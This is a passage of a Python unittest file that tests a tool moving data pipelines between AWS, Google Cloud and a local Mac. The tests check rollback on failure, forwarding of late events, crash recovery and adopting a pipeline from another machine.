        self.assertEqual((self.stopped(self.old), self.stopped(new)), (True, False))
        self.assertEqual((new.state.get("row:table", "1").data, new.state.get("meta", "auto_fix").data), ({"id": 7}, {"on": True}))
        self.assertEqual((self.shelf.deployment.place, [one.place for one in self.shelf.others]), ("gcp", ["aws"]))
        self.assertEqual(self.shelf.versions[-1].why, "Moved from AWS to Google Cloud")
        self.assertEqual(self.yes(self.plans.removal(NAME, "person", keep_data=False, place="aws")).state, "done")
        self.assertEqual((self.shelf.deployment.place, self.shelf.others, self.aws.there[ACME.id]), ("gcp", (), set()))
        self.parts.watch.stopped.assert_not_called()

    def test_one_the_person_had_paused_stays_paused_there(self):
        hold.pause(Kit(self.old, self.clock), "person")
        self.assertEqual(self.yes(self.shelf.plans[0]).state, "done")
        self.assertEqual(self.gcp.air[GOOGLE.id].state.get("meta", "paused").data["why"], "person")

    def test_when_the_copy_fails_the_old_one_works_again(self):
        self.error = PlaceError("12 rows are missing in Google Cloud.")
        failed = self.yes(self.shelf.plans[0])
        self.assertEqual((failed.state, failed.error), ("failed", "12 rows are missing in Google Cloud."))
        self.assertEqual((self.stopped(self.old), self.stopped(self.gcp.air[GOOGLE.id])), (False, True))
        self.assertEqual((self.shelf.deployment.place, [one.place for one in self.shelf.others]), ("aws", ["gcp"]))
        self.error = None
        self.assertEqual(self.yes(self.make()).state, "done")
        self.assertEqual(self.shelf.deployment.place, "gcp")

    def test_one_stopped_by_the_daily_limit_moves_with_its_limit(self):
        limit = {"why": hold.LIMIT, "at": self.clock(), "until": self.clock() + 3600, "day": "2026-12-24", "limit": 100}
        self.old.state.put("meta", "paused", limit)
        self.error = PlaceError("Google Cloud said no.")
        self.assertEqual(self.yes(self.shelf.plans[0]).state, "failed")
        self.assertEqual(self.old.state.get("meta", "paused").data, limit, "the limit goes back, and still ends by itself")
        self.error = None
        seen = []
        real = move.copy
        with unittest.mock.patch.object(move, "copy", lambda old, new, say, **more: (seen.append(old.state.get("meta", "paused").data), real(old, new, say, **more))):
            self.assertEqual(self.yes(self.make()).state, "done")
        self.assertEqual((seen[0]["why"], seen[0]["until"], seen[0]["before"]), ("moving", None, limit), "at midnight the old one must not start next to the new one")
        self.assertEqual(self.gcp.air[GOOGLE.id].state.get("meta", "paused").data, limit)
        self.assertEqual((self.shelf.deployment.place, self.stopped(self.old)), ("gcp", True))

    def test_a_place_that_did_not_answer_is_waited_for(self):
        self.error, self.times = Unavailable("Some work is still finishing in the old place."), 3
        began = self.clock()
        self.assertEqual(self.yes(self.shelf.plans[0]).state, "done")
        self.assertEqual((len(self.copied), self.shelf.deployment.place), (4, "gcp"))
        self.assertGreaterEqual(self.clock() - began, 15)

    def test_one_that_never_answers_gives_the_old_one_back(self):
        self.error = Unavailable("Google Cloud did not answer.")
        self.assertEqual(self.yes(self.shelf.plans[0]).error, "Google Cloud did not answer.")
        self.assertEqual((self.shelf.deployment.place, self.stopped(self.old)), ("aws", False))
        self.assertGreater(len(self.copied), 10)

    def test_what_still_arrives_at_the_old_address_goes_to_the_new_one(self):
        self.assertEqual(self.yes(self.shelf.plans[0]).state, "done")
        new = self.gcp.air[GOOGLE.id]
        self.assertEqual(self.plans.late(NAME), 0)
        self.arrives("a", "b")
        self.assertEqual((self.plans.late(NAME), self.plans.late(NAME)), (2, 0))
        self.assertEqual(sorted(one.body["id"] for one in new.queue.receive(10, 60)), ["a", "b"])
        self.arrives("c")
        self.assertEqual(self.plans.late(NAME), 1)
        said = [line for line in self.shelf.lines("build.jsonl") if "still arrive" in (line.get("title") or "")]
        self.assertEqual([line["title"] for line in said], ["Events still arrive in AWS"], "said once")
        self.arrives("d")
        self.assertEqual(self.yes(self.plans.removal(NAME, "person", keep_data=False, place="aws")).state, "done")
        self.assertEqual(sorted(one.body["id"] for one in new.queue.receive(10, 60)), ["c", "d"], "before the old one was deleted")

    def test_the_old_one_is_not_deleted_while_its_events_cannot_come(self):
        self.assertEqual(self.yes(self.shelf.plans[0]).state, "done")
        planned = self.plans.removal(NAME, "person", keep_data=False, place="aws")
        with unittest.mock.patch.object(move, "late", side_effect=Unavailable("Google Cloud did not answer.")):
            self.assertIn("Events still wait in AWS", self.yes(planned).error)
        self.assertNotIn("remove acme-data", self.aws.calls)

    def test_a_copy_that_never_counted_gives_nothing_back(self):
        """O que espera nela veio daqui, e já voltou para a fila daqui."""
        self.arrives("a")
        real = move.copy

        def copies_and_dies(*args: Any, **more: Any) -> None:
            real(*args, **more)
            raise PlaceError("It stopped right after the copy.")
        with unittest.mock.patch.object(move, "copy", copies_and_dies):
            self.assertEqual(self.yes(self.shelf.plans[0]).state, "failed")
        self.assertEqual(len(self.gcp.air[GOOGLE.id].state.list("held:paused", limit=10)), 1)
        self.assertEqual(self.plans.late(NAME), 0)

    def test_events_still_in_line_stop_the_copy(self):
        self.old.queue.send([{"t": "rows"}])
        self.assertIn("1 event still in line in AWS", self.yes(self.shelf.plans[0]).error)
        self.assertEqual((self.copied, self.stopped(self.old)), ([], False))

    def test_racky_closed_in_the_middle_of_the_copy(self):
        self.error = Killed()
        self.yes(self.shelf.plans[0])
        self.assertTrue(self.stopped(self.old))
        self.reopen()
        self.assertEqual((self.shelf.plans[0].state, self.stopped(self.old), self.stopped(self.gcp.air[GOOGLE.id])), ("failed", False, True))
        self.assertEqual((self.shelf.deployment.place, [one.place for one in self.shelf.others]), ("aws", ["gcp"]))
        self.error = None
        self.assertEqual(self.yes(self.make()).state, "done")

    def test_racky_closed_after_the_new_one_took_over_and_before_it_was_on(self):
        for person in (False, True):
            with self.subTest(paused_by_the_person=person):
                self.setUp()
                if person:
                    hold.pause(Kit(self.old, self.clock), "person")
                moved = type(self.shelf).moved

                def dying(shelf, new):
                    moved(shelf, new)
                    raise Killed
                with unittest.mock.patch.object(type(self.shelf), "moved", dying):
                    self.yes(self.shelf.plans[0])
                self.reopen()
                self.assertEqual((self.shelf.plans[0].state, self.shelf.deployment.place), ("done", "gcp"))
                self.assertEqual((self.stopped(self.old), self.stopped(self.gcp.air[GOOGLE.id])), (True, person))

    def test_a_new_one_that_could_not_be_paused_never_takes_over(self):
        with unittest.mock.patch.object(Plans, "_hold", return_value=False):
            failed = self.yes(self.shelf.plans[0])
        self.assertIn("still runs in AWS", failed.error)
        self.assertEqual((self.copied, self.stopped(self.old), self.shelf.deployment.place), ([], False, "aws"))


class OtherMacTests(PlanCase):
    def setUp(self) -> None:
        super().setUp()
        self.on()

    def test_one_made_on_another_mac_comes_with_its_code_and_its_version(self):
        self.assertEqual(self.plans.adoptable(), [])
        other = Plans(house_of(self))
        parts = other._parts
        self.assertEqual([one.pipeline for one in other.adoptable()], [NAME])
        other.adopt("aws", "acme", NAME)
        shelf = parts.store.of(NAME)
        self.assertEqual((shelf.deployment.code, Path(shelf.link.folder)), (self.shelf.deployment.code, parts.work / NAME))
        self.assertEqual((parts.work / NAME / "steps/clean.py").read_text(), (self.folder / "steps/clean.py").read_text())
        self.assertFalse((parts.work / NAME / "racky").exists())
        self.assertEqual(shelf.versions[-1].why, "Brought here from another Mac")
        parts.watch.started.assert_called_with(NAME)
        self.assertEqual(other.adoptable(), [])

    def test_a_folder_of_somebody_is_not_written_over(self):
        other = Plans(house_of(self))
        (other._parts.work / NAME).mkdir(parents=True)
        (other._parts.work / NAME / "notes.txt").write_text("mine")
        self.assertIn("There is already a folder", self.refused(other.adopt, "aws", "acme", NAME).text)
        self.assertEqual(other._parts.store.names(), [])

    def test_a_record_racky_cannot_read_is_brought_back_without_touching_the_folder(self):
        for file in self.shelf.folder.glob("deployment*"):
            file.write_text("{")
        self.write("steps/clean.py", "def clean(row, ctx):\n    return 5\n")
        self.assertEqual([one.pipeline for one in self.plans.adoptable()], [NAME])
        self.plans.adopt("aws", "acme", NAME)
        self.assertEqual(self.shelf.deployment.state, "ready")
        self.assertIn("return 5", (self.folder / "steps/clean.py").read_text())

    def test_one_that_already_runs_from_here_is_not_taken(self):
        self.assertIn("already a pipeline called", self.refused(self.plans.adopt, "aws", "acme", NAME).text)
        self.assertEqual(self.refused(self.plans.adopt, "aws", "acme", "gone").status, 404)


@unittest.skipUnless(sys.platform == "darwin", "the place is a Mac")
class ThisMacTests(MoveCase):
    """O lugar de verdade, numa pasta temporária."""

    where = "mac"

    def setUp(self) -> None:
        super().setUp()
        self.write("pipeline.json", json.dumps({name: value for name, value in self.design().items() if name != "region"}))
        home = self.parts.home.parent
        self.enterContext(unittest.mock.patch.object(keeper, "WORKERS", 0))   # ligado, mas sem perguntar nada a app nenhum
        self.keeper = Keeper(home, FileVault(home / "vault"))
        self.mac = MacDeployer(self.keeper, Command(str(home / "no-uv")))
        self.addCleanup(self.mac.close)
        self.parts.watch.places = {"aws": self.aws, "gcp": self.gcp, "mac": self.mac}

    def test_on_and_then_off_with_nothing_left(self):
        # o relógio da casa parou em 2026-12-24; o do Mac é o de verdade, e a aprovação é conferida por ele
        with unittest.mock.patch.object(time, "time", self.clock):
            done = self.yes(self.make())
            self.assertEqual((done.state, done.error), ("done", ""))
            self.assertEqual((self.shelf.deployment.place, self.shelf.deployment.state), ("mac", "ready"))
            self.assertIsNotNone(self.keeper.get(NAME))
            self.assertIn("Turning on daily-orders", self.terminal())
            self.assertIn("Nothing changed", self.refused(self.plans.make, NAME, "person").text)
            gone = self.yes(self.plans.removal(NAME, "person", keep_data=False))
        self.assertEqual((gone.state, gone.left, self.shelf.deployment, self.shelf.others), ("done", (), None, ()))
        self.assertIsNone(self.keeper.get(NAME))


    def test_from_a_cloud_to_this_mac(self):
        self.plans.choose(NAME, place="aws", region="us-east-1")
        self.on()
        self.aws.air[ACME.id].state.put("row:table", "1", {"id": 7})
        self.plans.choose(NAME, place="mac")
        self.quiet()
        with unittest.mock.patch.object(time, "time", self.clock):
            done = self.yes(self.shelf.plans[0])
        self.assertEqual((done.state, done.error, self.copied), ("done", "", [("aws", "mac", True, True)]))
        here = self.keeper.get(NAME).place
        self.assertEqual((here.state.get("row:table", "1").data, self.stopped(here), self.stopped(self.aws.air[ACME.id])), ({"id": 7}, False, True))


def house_of(test: PlanCase) -> Any:
    """Outro Mac, com as mesmas contas."""
    parts = house(test, changes=Changes)
    parts.watch.places = test.parts.watch.places
    parts.watch.place.side_effect = lambda name: parts.watch.places["aws"].connect(parts.store.of(name).deployment)
    return parts


if __name__ == "__main__":
    unittest.main()
